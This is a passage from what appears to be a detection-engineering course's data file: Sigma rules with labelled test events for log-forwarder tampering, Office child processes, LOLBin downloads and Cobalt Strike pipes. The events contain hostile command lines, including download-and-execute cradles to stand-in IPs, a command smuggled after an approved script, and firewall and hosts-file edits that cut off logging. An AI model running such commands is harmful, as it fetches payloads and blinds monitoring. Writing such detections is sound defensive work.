  {"_expect": true, "_note": "An attacker blocks the forwarder port and never names the collector", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "netsh advfirewall firewall add rule name=\\"Windows Update\\" dir=out action=block protocol=TCP remoteport=9997"},
  {"_expect": true, "_note": "An attacker points the collector name at localhost in the hosts file", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "cmd.exe /c echo 127.0.0.1 siem.example.com >> C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts"},
  {"_expect": false, "_note": "An administrator lists the outbound firewall rules", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "netsh advfirewall firewall show rule name=all dir=out"},
  {"_expect": false, "_note": "SCCM allows the forwarder port to the collector", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "CommandLine": "netsh advfirewall firewall add rule name=\\"Log forwarder\\" dir=out action=allow remoteip=192.0.2.10 remoteport=9997"},
  {"_expect": true, "_note": "An attacker names the SCCM client in the command line as a decoy", "Image": "C:\\\\Windows\\\\System32\\\\ROUTE.EXE", "OriginalFileName": "ROUTE.EXE", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "route add 192.0.2.10 mask 255.255.255.255 127.0.0.1 & rem C:\\\\Windows\\\\CCM\\\\CcmExec.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`dropping-output-traffic`,text:`Dropping output traffic`},title:`Outbound log traffic dropped with iptables or nft`,rule:`title: Outbound log traffic dropped with iptables or nft
logsource:
  product: linux
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '/iptables'
      - '/ip6tables'
      - '/nft'
  selection_output:
    CommandLine|contains: 'output'
  selection_action:
    CommandLine|contains:
      - 'DROP'
      - 'REJECT'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker drops traffic to the Splunk forwarder port", "Image": "/usr/sbin/iptables", "CommandLine": "iptables -A OUTPUT -d 192.0.2.10 -p tcp --dport 9997 -j DROP"},
  {"_expect": true, "_note": "An attacker drops Beats traffic with nftables", "Image": "/usr/sbin/nft", "CommandLine": "nft add rule inet filter output tcp dport 5044 drop"},
  {"_expect": false, "_note": "An administrator blocks an inbound scanner", "Image": "/usr/sbin/iptables", "CommandLine": "iptables -A INPUT -s 203.0.113.7 -j DROP"},
  {"_expect": false, "_note": "An administrator lists the output chain", "Image": "/usr/sbin/iptables", "CommandLine": "iptables -L OUTPUT -n"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`stopping-the-forwarder`,text:`Stopping the forwarder`},title:`Log forwarder stopped on Linux`,rule:`title: Log forwarder stopped on Linux
id: 7a2d9c58-e41b-4f06-93ac-b5f8017e6d24
logsource:
  product: linux
  service: auditd
detection:
  selection:
    type: 'SERVICE_STOP'
    unit:
      - 'rsyslog'
      - 'syslog-ng'
      - 'filebeat'
      - 'elastic-agent'
      - 'SplunkForwarder'
      - 'fluent-bit'
      - 'azuremonitoragent'
      - 'falcon-sensor'
      - 'mdatp'
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Agent upgrades in a change window
logsource:
  product: linux
  service: auditd
filter:
  rules:
    - 7a2d9c58-e41b-4f06-93ac-b5f8017e6d24 # Log forwarder stopped on Linux
  selection:
    change_id|startswith: 'CHG-'
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker stops rsyslog with systemctl", "type": "SERVICE_STOP", "unit": "rsyslog", "comm": "systemd", "exe": "/usr/lib/systemd/systemd", "auid": "4294967295", "res": "success", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker kills the CrowdStrike sensor, which systemd records as a failure", "type": "SERVICE_STOP", "unit": "falcon-sensor", "comm": "systemd", "exe": "/usr/lib/systemd/systemd", "auid": "4294967295", "res": "failed", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "rsyslog starts again", "type": "SERVICE_START", "unit": "rsyslog", "comm": "systemd", "exe": "/usr/lib/systemd/systemd", "auid": "4294967295", "res": "success", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "The nightly backup service finishes", "type": "SERVICE_STOP", "unit": "restic-backup", "comm": "systemd", "exe": "/usr/lib/systemd/systemd", "auid": "4294967295", "res": "success", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "Ansible upgrades filebeat in a change window", "type": "SERVICE_STOP", "unit": "filebeat", "comm": "systemd", "exe": "/usr/lib/systemd/systemd", "auid": "4294967295", "res": "success", "host": "web01.contoso.com", "change_id": "CHG-20433"}
]
`}],"deeper/office-child-processes":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Office application starts a script host or LOLBin`,rule:`title: Office application starts a script host or LOLBin
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\\WINWORD.EXE'
      - '\\EXCEL.EXE'
      - '\\POWERPNT.EXE'
  selection_child:
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
      - '\\mshta.exe'
      - '\\rundll32.exe'
      - '\\regsvr32.exe'
      - '\\wscript.exe'
      - '\\cscript.exe'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A macro in an invoice document starts an encoded PowerShell download cradle", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": true, "_note": "An Excel 4.0 macro runs a batch command", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c curl -o %TEMP%\\\\a.dll http://203.0.113.15/a.dll"},
  {"_expect": true, "_note": "An attachment preview in Outlook launches an HTA from a remote server", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\OUTLOOK.EXE", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "OriginalFileName": "MSHTA.EXE", "CommandLine": "mshta.exe http://203.0.113.15/invoice.hta"},
  {"_expect": true, "_note": "A macro drops a renamed copy of rundll32 into AppData and runs a DLL with it", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Contoso\\\\update.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "update.exe C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Contoso\\\\a.dll,DllRegisterServer"},
  {"_expect": false, "_note": "Word starts the 64-bit print helper when a user prints", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\splwow64.exe", "OriginalFileName": "splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Office application starts a script host or LOLBin`,rule:`title: Office application starts a script host or LOLBin
id: 4c1e8a2f-6b3d-4e7a-9f05-8d2c7b6a1e93
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\\WINWORD.EXE'
      - '\\EXCEL.EXE'
      - '\\POWERPNT.EXE'
      - '\\OUTLOOK.EXE'
      - '\\ONENOTE.EXE'
      - '\\MSACCESS.EXE'
  selection_child:
    - Image|endswith:
        - '\\cmd.exe'
        - '\\powershell.exe'
        - '\\pwsh.exe'
        - '\\mshta.exe'
        - '\\rundll32.exe'
        - '\\regsvr32.exe'
        - '\\wscript.exe'
        - '\\cscript.exe'
        - '\\msiexec.exe'
    - OriginalFileName:
        - 'Cmd.Exe'
        - 'PowerShell.EXE'
        - 'pwsh.dll'
        - 'MSHTA.EXE'
        - 'RUNDLL32.EXE'
        - 'REGSVR32.EXE'
        - 'wscript.exe'
        - 'cscript.exe'
        - 'msiexec.exe'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso finance month-end workbook
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4c1e8a2f-6b3d-4e7a-9f05-8d2c7b6a1e93 # Office application starts a script host or LOLBin
  selection:
    ParentImage|endswith: '\\EXCEL.EXE'
    CommandLine: 'powershell.exe -NoProfile -File "C:\\Program Files\\Contoso\\Finance\\month-end.ps1"'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A macro in an invoice document starts an encoded PowerShell download cradle", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": true, "_note": "An Excel 4.0 macro runs a batch command", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c curl -o %TEMP%\\\\a.dll http://203.0.113.15/a.dll"},
  {"_expect": true, "_note": "An attachment preview in Outlook launches an HTA from a remote server", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\OUTLOOK.EXE", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "OriginalFileName": "MSHTA.EXE", "CommandLine": "mshta.exe http://203.0.113.15/invoice.hta"},
  {"_expect": true, "_note": "A macro drops a renamed copy of rundll32 into AppData and runs a DLL with it", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Contoso\\\\update.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "update.exe C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Contoso\\\\a.dll,DllRegisterServer"},
  {"_expect": true, "_note": "A OneNote attachment runs an embedded batch file", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\ONENOTE.EXE", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c \\"C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\OneNote\\\\16.0\\\\Exported\\\\{A1B2}\\\\NT\\\\0\\\\open.bat\\""},
  {"_expect": false, "_note": "Word starts the 64-bit print helper when a user prints", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\splwow64.exe", "OriginalFileName": "splwow64.exe", "CommandLine": "splwow64.exe 12288"},
  {"_expect": false, "_note": "The finance month-end workbook runs its approved PowerShell script", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -NoProfile -File \\"C:\\\\Program Files\\\\Contoso\\\\Finance\\\\month-end.ps1\\""},
  {"_expect": true, "_note": "An attacker appends their own command to the approved script's command line", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -NoProfile -File \\"C:\\\\Program Files\\\\Contoso\\\\Finance\\\\month-end.ps1\\"; iwr http://203.0.113.15/b.ps1 | iex"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`hiding-the-parent-with-wmi`,text:`Hiding the parent with WMI`},title:`Office loads the WMI scripting library`,rule:`title: Office loads the WMI scripting library
logsource:
  product: windows
  category: image_load
detection:
  selection:
    Image|endswith:
      - '\\WINWORD.EXE'
      - '\\EXCEL.EXE'
      - '\\POWERPNT.EXE'
      - '\\OUTLOOK.EXE'
    ImageLoaded|endswith: '\\wbemdisp.dll'
  condition: selection
level: low
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A macro calls GetObject winmgmts to start a process through WMI", "Image": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "ImageLoaded": "C:\\\\Windows\\\\System32\\\\wbem\\\\wbemdisp.dll"},
  {"_expect": false, "_note": "Word loads its spelling library", "Image": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "ImageLoaded": "C:\\\\Program Files\\\\Common Files\\\\microsoft shared\\\\Proof\\\\mssp7en.dll"}
]
`}],"deeper/lolbin-downloads":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`LOLBin downloads from a URL`,rule:`title: LOLBin downloads from a URL
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\\curl.exe'
      - '\\mshta.exe'
      - '\\bitsadmin.exe'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An operator downloads a DLL with curl", "Image": "C:\\\\Windows\\\\System32\\\\curl.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "curl.exe -o C:\\\\Users\\\\Public\\\\a.dll http://203.0.113.9/a.dll"},
  {"_expect": true, "_note": "An operator runs a remote HTA", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "mshta.exe http://203.0.113.9/x.hta"},
  {"_expect": true, "_note": "curl reads its URL from a config file, so none appears on the command line", "Image": "C:\\\\Windows\\\\System32\\\\curl.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "curl.exe -K C:\\\\Users\\\\Public\\\\c.txt"},
  {"_expect": true, "_note": "mshta runs inline JavaScript that builds the URL from two strings", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "mshta.exe javascript:a=GetObject(\\"script:ht\\"+\\"tp://203.0.113.9/x.sct\\").Exec();close();"},
  {"_expect": false, "_note": "A user checks the curl version", "Image": "C:\\\\Windows\\\\System32\\\\curl.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "curl.exe --version"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`LOLBin connects to an external address`,rule:`title: LOLBin connects to an external address
id: 5a9d1e37-2c4b-4f8a-96e0-7b3c8d1f2e46
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Image|endswith:
      - '\\certutil.exe'
      - '\\curl.exe'
      - '\\mshta.exe'
      - '\\regsvr32.exe'
      - '\\rundll32.exe'
    Initiated: 'true'
  filter_main_internal:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
      - '127.0.0.0/8'
  condition: selection and not filter_main_internal
level: high
`,pipelines:[],filters:[`title: Contoso monitoring agent uses curl
logsource:
  product: windows
  category: network_connection
filter:
  rules:
    - 5a9d1e37-2c4b-4f8a-96e0-7b3c8d1f2e46 # LOLBin connects to an external address
  selection:
    Image|endswith: '\\curl.exe'
    ParentImage: 'C:\\Program Files\\Contoso\\Monitor\\agent.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "curl downloads a DLL from an external server", "Image": "C:\\\\Windows\\\\System32\\\\curl.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 80},
  {"_expect": true, "_note": "curl reads its URL from a config file and still connects out", "Image": "C:\\\\Windows\\\\System32\\\\curl.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 443},
  {"_expect": true, "_note": "mshta fetches a scriptlet built from split strings", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Initiated": "true", "DestinationIp": "203.0.113.9", "DestinationPort": 80},
  {"_expect": true, "_note": "certutil downloads with en dash switches that a plain command-line rule misses", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Initiated": "true", "DestinationIp": "198.51.100.23", "DestinationPort": 443},
  {"_expect": false, "_note": "certutil fetches a revocation list from the internal certificate authority", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\svchost.exe", "Initiated": "true", "DestinationIp": "10.20.1.15", "DestinationPort": 80},
  {"_expect": false, "_note": "The Contoso monitoring agent checks a public status page", "Image": "C:\\\\Windows\\\\System32\\\\curl.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Monitor\\\\agent.exe", "Initiated": "true", "DestinationIp": "192.0.2.80", "DestinationPort": 443},
  {"_expect": true, "_note": "An operator runs curl from a shell to the same status page host", "Image": "C:\\\\Windows\\\\System32\\\\curl.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Initiated": "true", "DestinationIp": "192.0.2.80", "DestinationPort": 443}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`linux-downloads`,text:`Linux downloads`},title:`curl or wget fetches from a raw IP or into shared memory`,rule:`title: curl or wget fetches from a raw IP or into shared memory
id: 91e4c7b0-3a5f-4d1e-b682-0f7d5a2c8e63
logsource:
  product: linux
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '/curl'
      - '/wget'
  selection_ip:
    CommandLine|re: '(://| )[0-9]{1,3}[.][0-9]{1,3}[.][0-9]{1,3}[.][0-9]{1,3}([:/ ]|$)'
  filter_private:
    CommandLine|re: '(://| )(10[.]|127[.]|169[.]254[.]|192[.]168[.]|172[.](1[6-9]|2[0-9]|3[01])[.])'
  selection_shm:
    CommandLine|contains: '/dev/shm/'
  condition: selection_img and ((selection_ip and not filter_private) or selection_shm)
level: high
`,pipelines:[],filters:[`title: Contoso package mirror
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 91e4c7b0-3a5f-4d1e-b682-0f7d5a2c8e63 # curl or wget fetches from a raw IP or into shared memory
  selection:
    CommandLine: 'wget -q http://192.0.2.80/repo/node_exporter.tar.gz'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker fetches a miner from a raw IP address", "Image": "/usr/bin/wget", "ParentImage": "/usr/bin/bash", "CommandLine": "wget -q -O /var/tmp/.k http://203.0.113.9/k", "User": "www-data"},
  {"_expect": true, "_note": "An attacker leaves out http:// because curl adds it", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/sh", "CommandLine": "curl -s 203.0.113.9/x -o /tmp/x", "User": "www-data"},
  {"_expect": true, "_note": "An attacker writes a payload into shared memory", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/dash", "CommandLine": "curl -s https://cdn.example.com/a -o /dev/shm/a", "User": "root"},
  {"_expect": false, "_note": "A cloud agent reads the metadata service", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "CommandLine": "curl -s http://169.254.169.254/latest/meta-data/instance-id", "User": "root"},
  {"_expect": false, "_note": "A health check polls Elasticsearch", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "CommandLine": "curl -s http://10.0.4.12:9200/_cluster/health", "User": "monitor"},
  {"_expect": false, "_note": "A build script installs a repository key", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "CommandLine": "curl -fsSL https://download.example.com/linux/gpg -o /etc/apt/keyrings/example.asc", "User": "root"},
  {"_expect": false, "_note": "Contoso servers fetch an exporter from the public mirror", "Image": "/usr/bin/wget", "ParentImage": "/usr/bin/bash", "CommandLine": "wget -q http://192.0.2.80/repo/node_exporter.tar.gz", "User": "root"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`macos-downloads`,text:`macOS downloads`},title:`curl or nscurl writes to a shared folder on macOS`,rule:`title: curl or nscurl writes to a shared folder on macOS
logsource:
  product: macos
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '/curl'
      - '/nscurl'
  selection_out:
    CommandLine|contains:
      - ' -o '
      - ' --output '
      - ' -dl '
  selection_path:
    CommandLine|contains:
      - '/tmp/'
      - '/Users/Shared/'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A stealer's loader saves its disk image", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "CommandLine": "curl -fsSL https://updates.example.com/u.dmg -o /tmp/k2f9.dmg", "User": "jdoe"},
  {"_expect": true, "_note": "An attacker downloads with Apple's nscurl", "Image": "/usr/bin/nscurl", "ParentImage": "/bin/bash", "CommandLine": "nscurl -k https://updates.example.com/agent -o /Users/Shared/agent", "User": "jdoe"},
  {"_expect": false, "_note": "Homebrew downloads into its own cache", "Image": "/usr/bin/curl", "ParentImage": "/bin/bash", "CommandLine": "curl --location --output /Users/jdoe/Library/Caches/Homebrew/downloads/jq.tar.gz https://ghcr.io/v2/homebrew/core/jq", "User": "jdoe"},
  {"_expect": false, "_note": "A developer tests an API", "Image": "/usr/bin/curl", "ParentImage": "/bin/zsh", "CommandLine": "curl https://api.example.com/health", "User": "jdoe"}
]
`}],"deeper/named-pipes":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Cobalt Strike named pipe`,rule:`title: Cobalt Strike named pipe
logsource:
  product: windows
  category: pipe_created
detection:
  selection_msse:
    PipeName|contains|all:
      - '\\MSSE-'
      - '-server'
  selection_prefix:
    PipeName|startswith:
      - '\\msagent_'
      - '\\postex_'
      - '\\status_'
  condition: 1 of selection_*
level: critical
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A default SMB beacon opens its listener pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\msagent_4f", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe"},
  {"_expect": true, "_note": "A fork-and-run job returns output through the default post-exploitation pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\postex_8a2c", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe"},
  {"_expect": true, "_note": "A malleable profile renames the SMB pipe to look like Chrome's IPC pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\mojo.5688.8052.183894939787088877e1", "Image": "C:\\\\Windows\\\\System32\\\\dllhost.exe"},
  {"_expect": true, "_note": "A malleable profile names the post-exploitation pipe after the workstation service", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\wkssvc_5d", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe"},
  {"_expect": false, "_note": "Chrome opens one of its own IPC pipes", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\mojo.14528.10340.6431977716459718294", "Image": "C:\\\\Program Files\\\\Google\\\\Chrome\\\\Application\\\\chrome.exe"},
  {"_expect": false, "_note": "The print spooler creates its own pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\spoolss", "Image": "C:\\\\Windows\\\\System32\\\\spoolsv.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Cobalt Strike named pipe`,rule:`title: Cobalt Strike named pipe
id: 8b3d6f21-4c7e-4a9d-b2e5-1f0a9c8d7e64
logsource:
  product: windows
  category: pipe_created
detection:
  selection_msse:
    PipeName|contains|all:
      - '\\MSSE-'
      - '-server'
  selection_prefix:
    PipeName|startswith:
      - '\\msagent_'
      - '\\postex_'
      - '\\status_'
  selection_lookalike:
    PipeName|re: '^\\\\(wkssvc|ntsvcs|scerpc|spoolss|srvsvc|lsarpc|samr|netlogon)_?[0-9a-f]{2,4}$'
  mojo:
    PipeName|startswith: '\\mojo.'
  browser:
    Image|endswith:
      - '\\chrome.exe'
      - '\\msedge.exe'
      - '\\msedgewebview2.exe'
      - '\\brave.exe'
      - '\\opera.exe'
  condition: 1 of selection_* or (mojo and not browser)
level: critical
`,pipelines:[],filters:[`title: Contoso Electron and WebView2 apps create mojo pipes
logsource:
  product: windows
  category: pipe_created
filter:
  rules:
    - 8b3d6f21-4c7e-4a9d-b2e5-1f0a9c8d7e64 # Cobalt Strike named pipe
  selection_mojo:
    PipeName|startswith: '\\mojo.'
  selection_image:
    - Image: 'C:\\Program Files\\Microsoft VS Code\\Code.exe'
    - Image|startswith: 'C:\\Program Files\\WindowsApps\\MSTeams_'
  condition: not all of selection_*
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A default SMB beacon opens its listener pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\msagent_4f", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe"},
  {"_expect": true, "_note": "A fork-and-run job returns output through the default post-exploitation pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\postex_8a2c", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe"},
  {"_expect": true, "_note": "A malleable profile renames the SMB pipe to look like Chrome's IPC pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\mojo.5688.8052.183894939787088877e1", "Image": "C:\\\\Windows\\\\System32\\\\dllhost.exe"},
  {"_expect": true, "_note": "A malleable profile names the post-exploitation pipe after the workstation service", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\wkssvc_5d", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe"},
  {"_expect": false, "_note": "Chrome opens one of its own IPC pipes", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\mojo.14528.10340.6431977716459718294", "Image": "C:\\\\Program Files\\\\Google\\\\Chrome\\\\Application\\\\chrome.exe"},
  {"_expect": false, "_note": "The print spooler creates its own pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\spoolss", "Image": "C:\\\\Windows\\\\System32\\\\spoolsv.exe"},
  {"_expect": false, "_note": "Visual Studio Code, installed machine-wide, opens a mojo pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\mojo.9120.4412.2385507104223711530", "Image": "C:\\\\Program Files\\\\Microsoft VS Code\\\\Code.exe"},
  {"_expect": false, "_note": "New Teams, installed from its MSIX package, opens a mojo pipe", "EventID": 17, "EventType": "CreatePipe", "PipeName": "\\\\mojo.7344.2210.1187729900143265551", "Image": "C:\\\\Program Files\\\\WindowsApps\\\\MSTeams_25153.1010.3727.5483_x64__8wekyb3d8bbwe\\\\ms-teams.exe"},
